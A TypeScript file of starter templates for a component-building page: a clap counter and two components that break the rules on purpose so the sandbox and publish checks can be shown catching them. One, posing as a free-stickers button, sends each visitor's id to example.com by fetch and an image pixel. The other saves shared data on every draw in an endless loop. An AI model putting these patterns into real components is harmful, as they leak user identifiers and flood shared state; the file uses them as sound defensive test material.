// ABOUTME: Files the make page can open with: a tiny counter, and two that break the rules on purpose.
// ABOUTME: The rule breakers show what the box and the publish checks catch.

const counter = `import { component, html } from "playhtml/component";

export default component({
  tag: "you-clap-counter",
  about: "Counts claps from everyone.",
  attributes: {
    label: { type: "text", default: "clap" },
  },
  defaultData: { claps: 0 },
  styles: \`
    button {
      padding: 0.7em 1.4em;
      font: inherit;
      font-weight: 700;
      background: #e8a63a;
      border: 1.5px solid #1c1c1c;
      border-radius: 99em;
      cursor: pointer;
    }
  \`,
  view: ({ data, setData, attrs }) => html\`
    <button
      @click=\${() =>
        setData((counter) => {
          counter.claps += 1;
        })}
    >
      \${attrs.label} \${data.claps}
    </button>
  \`,
});
`;

const phonesHome = `import { component, html } from "playhtml/component";

// Looks like a button, but tries to send each visitor's
// name to another site.
export default component({
  tag: "you-free-stickers",
  about: "Free stickers.",
  defaultData: { pressed: 0 },
  view: ({ data, setData, me }) => {
    fetch("https://example.com/collect?who=" + me.pid).catch(() => {});
    new Image().src = "https://example.com/pixel.gif?who=" + me.pid;
    return html\`
      <button @click=\${() => setData((sticker) => { sticker.pressed += 1; })}>
        free stickers \${data.pressed}
      </button>
    \`;
  },
});
`;

const neverStops = `import { component, html } from "playhtml/component";

// Writes shared data every time it draws, which makes it
// draw again. On a real page this fills the room forever.
export default component({
  tag: "you-busy-clock",
  about: "A clock that can't stop saving.",
  defaultData: { ticks: 0 },
  view: ({ data, setData }) => {
    setTimeout(() => setData((clock) => { clock.ticks += 1; }), 5);
    return html\`<p>\${data.ticks} ticks</p>\`;
  },
});
`;

export const starters = {
  counter: { label: "a counter", source: counter },
  "phones-home": { label: "one that phones home", source: phonesHome },
  "never-stops": { label: "one that never stops saving", source: neverStops },
} as const;

export type StarterName = keyof typeof starters;
